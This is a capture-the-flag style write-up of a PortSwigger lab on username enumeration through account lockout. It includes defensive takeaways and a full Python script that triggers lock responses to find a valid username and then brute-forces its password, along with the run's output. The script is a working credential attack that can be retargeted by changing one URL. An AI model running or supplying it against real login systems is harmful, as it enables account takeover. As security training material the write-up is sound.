# Username enumeration via account lock

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The lab used account locking as a username oracle. Five failed attempts for each candidate produced a lock response for `apple`. Password testing found `harley`, and signing in completed the lab.

## Defensive takeaways

- Use equivalent public failure responses for unknown, active, and locked accounts.
- Record lockout events in restricted authentication logs. Verify that counters belong to the intended account.

## Defensive references

- [Username enumeration through authentication responses](../../../defense/techniques/username-enumeration.md)
- [Login throttling and trusted client identity](../../../defense/techniques/login-throttling.md)
- [Review throttling and lockout](../../../defense/playbooks/login-query-review.md#review-throttling-and-lockout)

<!-- /brain:report -->

## Lab introduction

> This lab is vulnerable to username enumeration. It uses account locking, but this contains a logic flaw. To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.

Account locking is an enumeration oracle when the locked state is observable. An unknown account never reaches the lock, an existing account can be pushed into it with repeated failures, and the response that announces the lock tells the attacker which case applied.

---

## Capture the login request in Burp Suite

### Use a custom Python script for repeated attempts

The request was captured in Burp Suite and sent to Intruder. The Community
edition was too slow for the repeated attempts, so the recorded test used a
Python script. The extract is stored as
[brute-force-account-lock.py](../../../scripts/login-username-enumeration/brute-force-account-lock.py).
It sends five invalid passwords per candidate and treats a response without
the generic error as a valid username. The `BASE` value is the recorded lab
URL; change it for another target.
```python
#!/usr/bin/env python3
import requests

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"


BASE = 'https://0a3b006f044ea1ad81961152000e0072.web-security-academy.net'


def username_enum(usernames: str = 'usernames.txt') -> str:

    text_to_check = "Invalid username or password."
    count_usernames = 0
    with open(usernames) as f:

        for username in f:

            username = username.strip()
            payload = {'username': username, 'password': 'wrong_password'}
            count_usernames += 1

            print(f"{CYAN}Username Number: {count_usernames}")
            for i in range(5):
                r = requests.post(
                    f'{BASE}/login',
                    data=payload)
                print(f"{CYAN}[TRY]{RESET} username={username:<20} "
                      f"status={DIM}{r.status_code}{RESET}"
                      f"  attempt={i + 1}/5")

                if text_to_check not in r.text:
                    print(f"{GREEN}{BOLD}[+] VALID USERNAME FOUND: "
                          f"{username}{RESET}")
                    return username


def brute_force(username: str, passwords: str = 'passwords.txt') -> str:

    count_total = 0
    error_1 = (
        'You have made too many incorrect login attempts. '
        'Please try again in 1 minute(s).'
    )
    error_2 = 'Invalid username or password.'

    with open(passwords) as f:
        for password in f:

            password = password.strip()
            payload = {'username': username, 'password': password}

            r = requests.post(
                f'{BASE}/login',
                data=payload,
                allow_redirects=False,
            )

            print(f"{CYAN}[TRY]{RESET} #{count_total:<3} "
                  f"password={password:<20} "
                  f"status={DIM}{r.status_code}{RESET}")

            count_total += 1

            if error_1 not in r.text and error_2 not in r.text:
                print(
                    f"{GREEN}{BOLD}[+] VALID PASSWORD FOUND: "
                    f"{password}{RESET}"
                )
                return password


if __name__ == "__main__":
    username = username_enum()
    if username:
        brute_force(username, 'passwords.txt')

```

### Execute the script
```bash
python3 brute-force-account-lock.py
```

**Output**
```text
[TRY] username=app1                 status=200  attempt=5/5
Username Number: 74
[TRY] username=apple                status=200  attempt=1/5
[TRY] username=apple                status=200  attempt=2/5
[TRY] username=apple                status=200  attempt=3/5
[TRY] username=apple                status=200  attempt=4/5
[+] VALID USERNAME FOUND: apple
[TRY] #34  password=jordan               status=200
[TRY] #35  password=jennifer             status=200
[TRY] #36  password=zxcvbnm              status=200
[TRY] #37  password=asdfgh               status=200
[TRY] #38  password=hunter               status=200
[TRY] #39  password=buster               status=200
[TRY] #40  password=soccer               status=200
[TRY] #41  password=harley               status=200
[+] VALID PASSWORD FOUND: harley
```

### Sign in with the recovered account

The lock response exposed `apple`. Password testing returned `harley`, and the
sign-in completed the lab.

## Lab completion

Signing in as `apple` with `harley` completed the lab.

## Related notes

- [Account-lock username enumeration](../../../techniques/creds/account-lock-enumeration.md)
- [Recorded account-lock loop](../../../scripts/login-username-enumeration/brute-force-account-lock.py)
- [Login throttling and lockout failures](../../../techniques/creds/login-throttling-failures.md)
- [Username enumeration through authentication responses](../../../defense/techniques/username-enumeration.md)
- [Login throttling and trusted client identity](../../../defense/techniques/login-throttling.md)
- [Burp Suite HTTP history for traffic review](../../../defense/tools/burp-http-history.md#compare-captured-login-responses)
